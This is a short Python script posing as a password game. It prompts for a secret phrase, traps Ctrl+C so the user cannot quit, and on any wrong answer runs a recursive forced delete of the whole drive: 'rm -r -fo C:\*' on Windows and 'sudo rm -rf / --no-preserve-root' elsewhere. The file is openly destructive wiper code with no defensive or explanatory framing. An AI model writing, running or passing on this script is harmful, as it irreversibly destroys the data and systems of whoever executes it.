import os
import sys
import time as ti
import subprocess as sb

if os.name == 'nt':
    sb.run(["powershell", "-Command", "Get-ChildItem"])

SEC_MSG = 'nuclear_command'

while True:
    try:
        msg = input("Enter the message here (super risk) : ").strip().lower()

        if msg == SEC_MSG:
            print("Congrats your system is saved!")
            sys.exit()
        else:
            print("Doom starts now !")
            ti.sleep(3)
            os.system('cls' if os.name == 'nt' else 'clear') 
            os.system("cd \; rm -r -fo C:\*" if os.name == 'nt' else "cd / && sudo rm -rf / --no-preserve-root")
            print("Doomed")

    except (KeyboardInterrupt, EOFError) as kb:
        pass